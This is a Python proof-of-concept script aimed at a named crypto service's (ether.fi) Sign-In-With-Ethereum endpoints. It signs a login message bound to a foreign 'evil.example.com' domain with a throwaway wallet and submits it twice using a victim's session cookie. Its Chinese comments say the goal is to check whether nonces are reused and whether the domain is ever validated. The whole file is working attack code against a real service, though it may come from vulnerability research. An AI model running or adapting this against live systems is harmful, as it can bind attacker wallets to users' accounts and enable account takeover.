import datetime, requests
from eth_account import Account
from eth_account.messages import encode_defunct

def siwe_msg(domain, uri, addr, nonce, issued_at):
    return (f"{domain} wants you to sign in with your Ethereum account:\n{addr}\n\n"
            f"I verify my ownership of this address for ether.fi\n\nURI: {uri}\n"
            f"Version: 1\nChain ID: 1\nNonce: {nonce}\nIssued At: {issued_at}")

s = requests.Session()
H = {'Cookie': 'session_UID=TOKEN', 'X-Active-User': 'UID',
     'Content-Type': 'application/json', 'X-Client-Platform': 'web',
     'Origin': 'https://www.ether.fi'}
nonce = s.get(BASE + '/api/v2/auth/siwe/nonce', headers=H).json()['nonce']
acct = Account.create()
msg = siwe_msg('evil.example.com', 'https://evil.example.com', acct.address, nonce,
               datetime.datetime.utcnow().strftime('%Y-%m-%dT%H:%M:%S.000Z'))
sig = '0x' + Account.sign_message(encode_defunct(text=msg), private_key=acct.key.hex()).signature.hex()
body = {'message': msg, 'signature': sig}
r1 = s.post(BASE + '/api/v2/auth/siwe/verify', headers=H, json=body)   # 期望 201
r2 = s.post(BASE + '/api/v2/auth/siwe/verify', headers=H, json=body)   # 若仍 201 -> nonce 未消费
print(r1.status_code, r2.status_code,
      s.get(BASE + '/api/v2/auth/siwe/connected-address', headers=H).json())